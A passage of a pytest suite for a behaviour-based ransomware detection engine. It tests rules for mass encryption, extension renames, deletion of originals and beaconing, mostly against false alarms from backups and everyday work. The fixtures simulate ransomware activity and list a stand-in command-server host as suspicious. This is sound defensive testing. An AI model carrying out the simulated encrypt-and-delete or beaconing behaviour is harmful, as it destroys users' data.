                          pid=pid, process=f"proc{pid}")
        )
    assert len(engine._actors) <= 512       # noqa: SLF001
    assert engine.stats()["observed"] == 3_000


def test_unattributed_events_land_in_the_none_bucket(config):
    engine = BehaviorEngine(config)
    t = 20_000.0
    for i in range(40):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_MODIFY, timestamp=t,
                          path=f"/home/u/docs/f{i}.dat", size=4_096, entropy=5.0)
        )
        t += 0.01
    assert engine.verdict_for(None) is not None
    assert MASS_MODIFY in rules_fired(engine, None)
    assert engine.verdict_for(12345) is None
    assert [v.pid for v in engine.verdicts()] == [None]


def test_reset_clears_everything(config):
    engine = BehaviorEngine(config)
    ransomware_burst(engine)
    assert engine.verdicts()
    engine.reset()
    assert engine.verdicts() == []
    assert engine.verdict_for(4242) is None
    assert engine.stats()["actors"] == 0


def test_disabled_engine_observes_nothing(config):
    config.behavior_enabled = False
    engine = BehaviorEngine(config)
    assert engine.observe(
        BehaviorEvent(kind=BehaviorKind.FILE_MODIFY, path="/x", entropy=8.0, size=10)
    ) == []
    assert engine.verdicts() == []


def test_touched_paths_are_recorded_and_bounded(config):
    engine = BehaviorEngine(config)
    t = 21_000.0
    for i in range(500):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_MODIFY, timestamp=t,
                          path=f"/home/u/docs/f{i}.dat", pid=1300, process="x",
                          size=1_000, entropy=5.0)
        )
        t += 0.01
    verdict = engine.verdict_for(1300)
    assert 0 < len(verdict.touched_paths) <= 256
    assert verdict.event_count == 500


def test_garbage_input_is_survivable(config):
    engine = BehaviorEngine(config)
    assert engine.observe("nie jestem zdarzeniem") == []    # type: ignore[arg-type]
    assert engine.observe(None) == []                        # type: ignore[arg-type]


# --------------------------------------------------------------------------
# Everyday work, and attacks that try to look like it
# --------------------------------------------------------------------------
def test_a_long_backup_does_not_add_up_to_an_attack(config):
    """Five minutes of copying photos: the same weak hint over and over."""
    engine = BehaviorEngine(config)
    for i in range(3000):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=1e6 + i * 0.1, size=1000,
                          path=f"/home/u/kopia/plik{i}.jpg", pid=70, process="kopia", entropy=7.9)
        )
    assert not severity_at_least(engine.verdict_for(70).severity, Severity.HIGH)


def test_a_repository_is_not_a_worm(config):
    """Every package has an ``__init__.py``, and it is often the same one."""
    engine = BehaviorEngine(config)
    names = ("__init__.py", "index.js", "package.json", "LICENSE")
    for i in range(80):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=1e6 + i * 0.05, size=300,
                          path=f"/home/u/repo/pkg{i // 4}/{names[i % 4]}", pid=71,
                          process="pobieracz", entropy=4.5,
                          extra={"content_hash": names[i % 4] * 4})
        )
    assert PROPAGATION not in rules_fired(engine, 71)


def test_renaming_photos_is_not_changing_their_type(config):
    engine = BehaviorEngine(config)
    for i in range(30):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_RENAME, timestamp=1e6 + i, pid=72,
                          old_path=f"/z/IMG_{i}.nef", path=f"/z/Wakacje_{i}.nef",
                          process="menedzer", size=9, entropy=7.9)
        )
    assert rules_fired(engine, 72) == set()


def test_encrypting_slowly_does_not_help(config):
    """One document every twelve seconds, never three within the usual window."""
    engine = BehaviorEngine(config)
    for i in range(12):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_MODIFY, timestamp=1e6 + i * 12, pid=73,
                          process="cierpliwy", path=f"/d/u{i}.txt", size=5000, entropy=7.95,
                          extra={"prev_size": 5000, "prev_entropy": 4.2})
        )
    assert ENCRYPT in rules_fired(engine, 73)


def test_guilt_is_not_inherited_with_the_number(config):
    """The system gives the pid of a program that ended to the next one."""
    engine = BehaviorEngine(config)
    ransomware_burst(engine, pid=74, process="zly")
    assert severity_at_least(engine.verdict_for(74).severity, Severity.HIGH)
    engine.observe(BehaviorEvent(kind=BehaviorKind.PROCESS_STOP, timestamp=1_100.0, pid=74))
    engine.observe(
        BehaviorEvent(kind=BehaviorKind.PROCESS_START, timestamp=1_101.0, pid=74,
                      process="libreoffice", extra={"create_time": 1_101.0})
    )
    assert rules_fired(engine, 74) == set()


@pytest.mark.parametrize(
    "host, suspicious",
    [
        ("198.51.100.7", True), ("127.0.0.1", True), ("c2.example", True),
        # Home Assistant polling an ESP32, a printer, a thermostat.
        ("192.168.1.23", False), ("10.0.0.5", False), ("fe80::1", False), ("esp32.local", False),
    ],
)
def test_devices_at_home_are_not_command_servers(config, host, suspicious):
    engine = BehaviorEngine(config)
    for i in range(8):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.NET_CONNECT, timestamp=1e6 + i * 10, pid=75,
                          process="hass", remote_host=host, remote_port=6053)
        )
    assert (BEACON in rules_fired(engine, 75)) is suspicious


@pytest.mark.parametrize("every", [5, 10, 14])
def test_asking_many_servers_is_not_more_suspicious_than_asking_one(config, bus, every):
    """Is the server up?  A home-made monitor asks a dozen of them all day long.

    Each server used to count as another piece of evidence.
    """
    engine = BehaviorEngine(config, bus)
    for turn in range(20):
        for server in range(12):
            engine.observe(
                BehaviorEvent(kind=BehaviorKind.NET_CONNECT, pid=80, process="dostepnosc",
                              timestamp=1e6 + turn * every + server * 0.05,
                              remote_host=f"198.51.100.{server}", remote_port=443)
            )
    verdict = engine.verdict_for(80)
    assert [d.rule for d in verdict.detections] == [BEACON]
    assert verdict.severity is Severity.CLEAN, verdict.score
    assert len(bus.history(types={EventType.BEHAVIOR_ALERT})) <= 1 + 20 * every // 120


def restored_backup(engine: BehaviorEngine, pid: int = 81) -> None:
    """The home folder of somebody who writes programs."""
    files = [".bashrc", ".profile"]
    for project in ("czujnik", "bramka", "sklep", "biblioteka"):
        files += [f"{project}/gradlew.bat", *(f"{project}/Klasa{n}.java" for n in range(12))]
    for number, name in enumerate(files):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=1e6 + number * 0.02, pid=pid,
                          process="kopia", path=f"/home/u/odtworzone/{name}", size=900, entropy=4.8,
                          extra={"content_hash": name.rpartition("/")[2] * 9})
        )


def test_weak_hints_do_not_vouch_for_each_other(config):
    engine = BehaviorEngine(config)
    restored_backup(engine)
    verdict = engine.verdict_for(81)
    assert {d.rule for d in verdict.detections} == {AUTOSTART, PROPAGATION, MASS_MODIFY}
    assert not severity_at_least(verdict.severity, Severity.HIGH), verdict.score
    bulk = next(d for d in verdict.detections if d.rule == MASS_MODIFY)
    assert bulk.confidence < 0.6, "nic przekonującego za tym nie stoi"


def test_a_convincing_reason_still_raises_the_weak_ones(config):
    engine = BehaviorEngine(config)
    restored_backup(engine)
    for number in range(4):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_MODIFY, timestamp=1e6 + 3 + number, pid=81,
                          process="kopia", path=f"/home/u/umowa{number}.docx", size=5000,
                          entropy=7.95, extra={"fits_name": False})
        )
    assert severity_at_least(engine.verdict_for(81).severity, Severity.HIGH)


def test_many_readme_files_and_one_odd_name_prove_nothing(config):
    """The sources of some program, unpacked."""
    engine = BehaviorEngine(config)
    now = 1e6
    for number in range(40):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=now + number * 0.02, pid=82,
                          process="pobieracz", path=f"/z/pakiet{number}/README.txt", size=400,
                          entropy=4.4)
        )
    engine.observe(
        BehaviorEvent(kind=BehaviorKind.FILE_RENAME, timestamp=now + 1, pid=82, process="pobieracz",
                      old_path="/z/a.txt", path="/z/a.txt.stare", size=400, entropy=4.4)
    )
    verdict = engine.verdict_for(82)
    assert max(d.confidence for d in verdict.detections) < 0.6
    assert verdict.severity is Severity.LOW


def test_counts_are_in_proper_polish():
    from aegis.engine.verdict import count_pl

    forms = ("plik", "pliki", "plików")
    assert [count_pl(n, *forms) for n in (0, 1, 2, 4, 5, 12, 14, 21, 22, 112, 124)] == [
        "0 plików", "1 plik", "2 pliki", "4 pliki", "5 plików", "12 plików", "14 plików",
        "21 plików", "22 pliki", "112 plików", "124 pliki",
    ]


@pytest.mark.parametrize("copies_first", [True, False], ids=["kopia-potem-kasowanie", "odwrotnie"])
def test_it_does_not_matter_who_deleted_the_originals(config, bus, copies_first):
    """Without the watchdog package, renaming looks like a new file and a deletion that
    nobody can be found to have made.  The two were never put together."""
    engine = BehaviorEngine(config, bus)
    now = 1e6

    def copy(number: int) -> None:
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE, timestamp=now, path=f"/d/umowa{number}.pdf.locked",
                pid=76, process="zly", size=5000, entropy=7.95,
                extra={"fits_name": False, "recognised": False},
            )
        )

    def delete(number: int) -> None:
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_DELETE, timestamp=now, path=f"/d/umowa{number}.pdf")
        )

    for step in (copy, delete) if copies_first else (delete, copy):
        for number in range(12):
            step(number)
            now += 0.01
    assert {ENCRYPT, RENAME_EXT} <= rules_fired(engine, 76)
    assert len(engine.lost_files(76)) == 12
    assert severity_at_least(engine.verdict_for(76).severity, Severity.HIGH)
    assert ENCRYPT not in rules_fired(engine, None)
    assert any(event.payload.get("pid") == 76 for event in bus.history())


def test_deleting_other_files_does_not_make_a_copy_suspicious(config):
    """Somebody encrypts a copy of a few files, somebody else empties a folder."""
    engine = BehaviorEngine(config)
    for number in range(12):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE, timestamp=1e6 + number, pid=77, process="gpg2",
                path=f"/d/umowa{number}.pdf.tajne", size=5000, entropy=7.95,
                extra={"fits_name": False, "recognised": False},
            )
        )
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_DELETE, timestamp=1e6 + number, path=f"/d/stare{number}.pdf"
            )
        )
    assert ENCRYPT not in rules_fired(engine, 77)


# --------------------------------------------------------------------------
# What only looks like an attack
# --------------------------------------------------------------------------
def changed(engine: BehaviorEngine, kind: str, path: str, when: float, pid=None, **extra) -> None:
    """One file change with *noise* or something *sound* in it, as the watcher reports it."""
    noise = extra.get("noise", False)
    engine.observe(
        BehaviorEvent(
            kind=BehaviorKind(f"file_{kind}"), timestamp=when, path=path, pid=pid,
            process="program" if pid else None, size=5000, entropy=7.95 if noise else 4.5,
            old_path=extra.pop("old_path", None),
            extra={"noise": noise, "sound": not noise, "fits_name": None if noise else True,
                   "recognised": not noise, **extra},
        )
    )


def alarm(engine: BehaviorEngine, pid=None) -> bool:
    return bool({ENCRYPT, RENAME_EXT} & rules_fired(engine, pid))


@pytest.mark.parametrize("copies_first", [True, False])
def test_the_copy_is_deleted_as_well(config, copies_first):
    """``app.js.br`` next to ``app.js`` is no longer all that is left of it."""
    engine = BehaviorEngine(config)
    for number in range(12):
        changed(engine, "create", f"/d/m{number}.js.br", 1e6 + number, noise=True, copy=True)
    names = [f"/d/m{number}.js" for number in range(12)]
    doomed = [name + ".br" for name in names] + names if copies_first else names
    for number, name in enumerate(doomed):
        changed(engine, "delete", name, 1e6 + 60 + number / 100)
    assert alarm(engine) is not copies_first
    for number, name in enumerate(names):
        changed(engine, "delete", name + ".br", 1e6 + 61 + number / 100)
    assert engine.lost_files(None) == [] and not alarm(engine), "alarm zostaje odwołany"


def test_a_copy_under_a_new_name_is_the_same_copy(config):
    engine = BehaviorEngine(config)
    for number in range(12):
        name = f"/d/umowa{number}.docx"
        changed(engine, "create", name + ".tmp", 1e6 + number, 83, noise=True, copy=True)
        changed(engine, "rename", f"/d/{number}.zzz", 1e6 + 30 + number, noise=True, new=True,
                old_path=name + ".tmp")
        changed(engine, "delete", name, 1e6 + 60 + number)
    assert len(engine.lost_files(83)) == 12, "liczy się ten, kto ją zapisał"


def test_noise_makes_up_only_for_what_disappears_later(config):
    """A folder is cleared, and then encrypted backups are put into it."""
    for noise_first in (True, False):
        engine = BehaviorEngine(config)
        steps = [("create", "/d/{}.bak9"), ("delete", "/d/umowa{}.docx")]
        for turn, (kind, path) in enumerate(steps if noise_first else steps[::-1]):
            for number in range(12):
                changed(engine, kind, path.format(number), 1e6 + turn * 5 + number / 10, 84,
                        **({"noise": True, "copy": False} if kind == "create" else {}))
        assert alarm(engine, 84) is noise_first
        assert len(engine.lost_files(84)) == (12 if noise_first else 0)


def delete(engine: BehaviorEngine, number: int, when: float, pid=None) -> None:
    engine.observe(
        BehaviorEvent(
            kind=BehaviorKind.FILE_DELETE, timestamp=when, path=f"/d/umowa{number}.docx", pid=pid,
            size=4000 + 321 * number,
        )
    )


def encrypted_copy(engine: BehaviorEngine, number: int, when: float, pid=None, more: int = 28) -> None:
    """Of the document with that *number*, under a name that does not tell."""
    engine.observe(
        BehaviorEvent(
            kind=BehaviorKind.FILE_CREATE, timestamp=when, path=f"/kopia/{number:08x}", pid=pid,
            size=4000 + 321 * number + more, entropy=7.95,
            extra={"noise": True, "copy": False, "recognised": False},
        )
    )


def test_a_copy_belongs_to_the_document_that_is_as_long(config):
    engine = BehaviorEngine(config)
    for number in range(12):
        encrypted_copy(engine, number, 1e6 + number / 10, 84)
    for number in range(20, 32):                     # nobody has made a copy of these
        delete(engine, number, 1e6 + 5 + number / 10, 84)
    assert engine.lost_files(84) == [] and not alarm(engine, 84) and engine.losses() == []
    for number in range(12):
        delete(engine, number, 1e6 + 60 + number / 10, 84)
    assert sorted(engine.lost_files(84)) == sorted(f"/d/umowa{n}.docx" for n in range(12))
    assert alarm(engine, 84)
    losses = engine.losses()
    assert sorted(path for path, *_ in losses) == sorted(engine.lost_files(84))
    assert {pid for _path, _when, pid, _seen in losses} == {84} and engine.losses() == []


def test_the_alarm_is_taken_back_when_more_speaks_against_it(config):
    """Three deleted, and a copy of each.  Then it turns out that everything has one, and
    most of the originals are where they were: somebody is making a backup."""
    engine = BehaviorEngine(config)
    for number in range(5):
        encrypted_copy(engine, number, 1e6 + number / 10)
    for number in range(3):
        delete(engine, number, 1e6 + 1 + number / 10)
    assert alarm(engine) and len(engine.lost_files(None)) == 3
    for number in range(100, 110):
        encrypted_copy(engine, number, 1e6 + 1.2)
    assert not alarm(engine) and engine.lost_files(None) == []


def packed_and_deleted(engine: BehaviorEngine, packed: int, deleted: int, by=None) -> None:
    """So many documents into one file, by 84, and so many away."""
    engine.observe(
        BehaviorEvent(
            kind=BehaviorKind.FILE_CREATE, timestamp=1e6, path="/d/wszystko.enc", pid=84,
            process="pakuje", size=packed * 101_888 + 10_272, entropy=7.99,
            extra={"noise": True, "copy": False, "recognised": False},
        )
    )
    for number in range(deleted):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_DELETE, timestamp=1e6 + 5 + number / 10,
                path=f"/d/umowa{number}.docx", size=101_000, pid=by, process="pakuje" if by else None,
            )
        )


@pytest.mark.parametrize("by", [None, 84], ids=["nie-wiadomo-kto-usunal", "ten-sam-program"])
def test_everything_went_into_one_file(config, bus, by):
    engine, told = BehaviorEngine(config, bus), []
    bus.subscribe(lambda event: told.append(event.message))
    packed_and_deleted(engine, 40, 40, by)
    engine.look_back(1e6 + 10)
    assert told == [], "może to jeszcze nie koniec"
    engine.look_back(1e6 + 11)
    engine.look_back(1e6 + 12)
    assert told == [
        "Behawior: Masowe usuwanie plików (PID 84, pakuje) - 40 dokumentów usuniętych; "
        "najpewniej są już tylko w zaszyfrowanym pliku wszystko.enc"
    ]
    verdict = engine.verdict_for(84)
    assert verdict.severity is Severity.MEDIUM, "nikogo się za to nie zatrzymuje"
    assert engine.losses() == [] and engine.lost_files(84) == []
    # So it was not needed any more, or it is somewhere else now.
    changed(engine, "delete", "/d/wszystko.enc", 1e6 + 90)
    assert engine.verdict_for(84).severity is Severity.LOW


@pytest.mark.parametrize("deleted", [3, 36, 44, 120])
def test_a_backup_and_documents_that_are_not_in_it(config, bus, deleted):
    """While they are being deleted there is a moment when it would fit."""
    engine, told = BehaviorEngine(config, bus), []
    bus.subscribe(told.append)
    packed_and_deleted(engine, 40, deleted)
    for second in range(200):
        engine.look_back(1e6 + second)
    assert told == []


def test_whose_work_it_was_becomes_clear_later(config):
    """Until somebody has been found, everything is on the account of nobody."""
    engine = BehaviorEngine(config)
    for number in range(6):
        encrypted_copy(engine, number, 1e6 + number / 10)
        delete(engine, number, 1e6 + 1 + number / 10)
    assert len(engine.lost_files(None)) == 6 and len(engine.losses()) == 6
    engine.adopt(ProcessInfo(91, "zly", created=5.0), since=1e6)
    assert len(engine.lost_files(91)) == 6 and engine.lost_files(None) == []
    assert alarm(engine, 91) and engine.losses() == [], "o tym już wiadomo"


@pytest.mark.parametrize("writer", [85, None], ids=["wiadomo-kto", "nie-wiadomo-kto"])
def test_the_old_version_put_aside_is_not_a_new_type(config, writer):
    """exiftool keeps ``zdjecie.jpg_original`` and writes ``zdjecie.jpg`` anew.  It is often
    clear who did one half of that, but not who did the other."""
    engine = BehaviorEngine(config)
    for number in range(40):
        name, now = f"/z/IMG_{number}.jpg", 1e6 + number * 0.1
        changed(engine, "rename", name + "_original", now, 85, old_path=name)
        changed(engine, "rename", name, now + 0.01, writer, old_path=name + "_exiftool_tmp")
    assert rules_fired(engine, 85) == {MASS_MODIFY}
    # Without the new version it is what it looks like.
    engine = BehaviorEngine(config)
    for number in range(40):
        name = f"/z/IMG_{number}.jpg"
        changed(engine, "rename", name + "_original", 1e6 + number * 0.1, 85, old_path=name)
    assert RENAME_EXT in rules_fired(engine, 85)


@pytest.mark.parametrize("extension", [".nef", ".kra", ".webm"])
def test_a_type_that_is_known_is_not_an_odd_name(config, extension):
    engine = BehaviorEngine(config)
    for number in range(30):
        changed(engine, "rename", f"/z/Wakacje {number}{extension}", 1e6 + number, 86,
                old_path=f"/z/IMG_{number}.jpg")
    assert RENAME_EXT not in rules_fired(engine, 86)


def test_repairing_the_damage_does_not_clear_who_did_it(config):
    engine = BehaviorEngine(config)
    for number in range(12):
        changed(engine, "modify", f"/d/umowa{number}.docx", 1e6 + number, 87, noise=True,
                fits_name=False)
    for number in range(12):
        changed(engine, "modify", f"/d/umowa{number}.docx", 1e6 + 20 + number, 88)
    assert alarm(engine, 87) and not alarm(engine, 88)
    # Whoever puts it right himself was only half-way through with writing it.
    for number in range(12):
        changed(engine, "modify", f"/d/umowa{number}.docx", 1e6 + 40 + number, 87)
    assert not alarm(engine, 87)


def rewritten(engine: BehaviorEngine, path: str, when: float, before: int, what: str = "to samo",
              pid: int | None = 90, kind: str = "picture") -> None:
    """A document that is in order.  Only what it holds may be the same as elsewhere."""
    engine.observe(
        BehaviorEvent(
            kind=BehaviorKind.FILE_MODIFY, timestamp=when, path=path, pid=pid, size=5000,
            entropy=7.9, extra={
                "document": True, "sound": True, "noise": False, "recognised": True,
                "fits_name": True, "kind": kind, "begins": what, "length_before": before,
            },
        )
    )


def test_many_documents_have_become_one_and_the_same(config):
    engine = BehaviorEngine(config)
    for number in range(8):
        rewritten(engine, f"/z/IMG_{number}.jpg", 1e6 + number, 4000 + 100 * number)
        assert len(engine.lost_files(90)) == (number + 1 if number >= 4 else 0)
    assert [path for path, *_ in engine.losses()] == [f"/z/IMG_{n}.jpg" for n in range(8)]
    detail = next(d.detail for d in engine.verdict_for(90).detections if d.rule == ENCRYPT)
    assert detail == "8 dokumentów zastąpionych tą samą treścią"
    rewritten(engine, "/z/IMG_3.jpg", 1e6 + 9, 5000, "z kopii")
    rewritten(engine, "/z/IMG_5.jpg", 1e6 + 9, 5000)                 # the same once more
    assert sorted(engine.lost_files(90)) == [f"/z/IMG_{n}.jpg" for n in range(8) if n != 3]
    assert engine.losses() == []


def test_documents_that_were_alike_before(config):
    """Forms, icons and empty files: what is the same everywhere was the same before."""
    engine = BehaviorEngine(config)
    for number in range(20):
        rewritten(engine, f"/z/ikona{number}.png", 1e6 + number, 3000)        # a new version
        rewritten(engine, f"/z/{number}.png", 1e6 + number, 5000, "logo")     # merely saved
        rewritten(engine, f"/z/puste{number}.png", 1e6 + number, 0, "nowe")   # had been empty
        rewritten(engine, f"/z/zdjecie{number}.jpg", 1e6 + number, 4000 + number, str(number))
    assert engine.lost_files(90) == [] and engine.losses() == []


def test_short_texts_are_often_alike(config):
    """Solutions are taken out of the exercises.  A page in the place of everything else,
    whatever that was, is something different."""
    engine = BehaviorEngine(config)
    for number in range(12):
        name = f"/kurs/{number}/" + ("test.py" if number % 2 else "zadanie.py")
        rewritten(engine, name, 1e6 + number, 900 + number, kind="text")
    assert engine.lost_files(90) == []
    for number, extension in enumerate((".txt", ".csv", ".html", ".py", ".md")):
        rewritten(engine, f"/d/plik{extension}", 1e6 + 20 + number, 7000 + number, "strona",
                  kind="text")
    assert len(engine.lost_files(90)) == 5


def test_every_end_of_a_document_has_a_name(config):
    engine = BehaviorEngine(config)
    ends = {"wiped": 1, "replaced": 5, "locked": 2, "": 4}
    for end, count in ends.items():
        for number in range(count):
            changed(engine, "modify", f"/d/{end}{number}.docx", 1e6 + number, 92, noise=True,
                    fits_name=False, **({end: True} if end else {}))
    detail = next(d.detail for d in engine.verdict_for(92).detections if d.rule == ENCRYPT)
    assert detail == (
        "4 dokumenty zamienione w szum, 1 dokument wymazany, "
        "5 dokumentów zastąpionych czymś innym, 2 dokumenty, których nie da się już odczytać"
    )
    assert len(engine.lost_files(92)) == 12


def test_an_archive_with_a_password_takes_the_place_of_a_document(config):
    """By itself it is the most ordinary thing, and so is one with many documents in it."""
    engine = BehaviorEngine(config)
    for number in range(8):
        path, now = f"/d/umowa{number}.docx", 1e6 + number
        changed(engine, "create", f"/d/umowa{number}.zip", now, 93, noise=False, recognised=True,
                sound=True, fits_name=True, locked_up=f"umowa{number}.docx", copy=True, original=path)
        assert engine.lost_files(93) == []
    changed(engine, "create", "/d/wszystko.zip", 1e6 + 20, 93, noise=False, recognised=True,
            sound=True, fits_name=True, locked_up="d/umowa0.docx", copy=False, original="/d/umowa0")
    assert not engine.encrypted_copy("/d/wszystko.zip") and engine.lost_files(93) == []
    for number in range(8):
        changed(engine, "delete", f"/d/umowa{number}.docx", 1e6 + 30 + number, 93)
    assert len(engine.lost_files(93)) == 8 and alarm(engine, 93)


def test_a_document_is_lost_only_once(config):
    """Copied, overwritten and deleted, as a thorough attack would do."""
    engine = BehaviorEngine(config)
    for number in range(12):
        name, now = f"/d/umowa{number}.docx", 1e6 + number
        changed(engine, "create", name + ".wncry", now, 89, noise=True, copy=True)
        changed(engine, "modify", name, now + 0.1, 89, noise=True, wiped=True, fits_name=False)
        changed(engine, "delete", name, now + 0.2, 89)
    assert len(engine.lost_files(89)) == 12
    detail = next(d.detail for d in engine.verdict_for(89).detections if d.rule == ENCRYPT)
    assert detail == "12 dokumentów wymazanych"
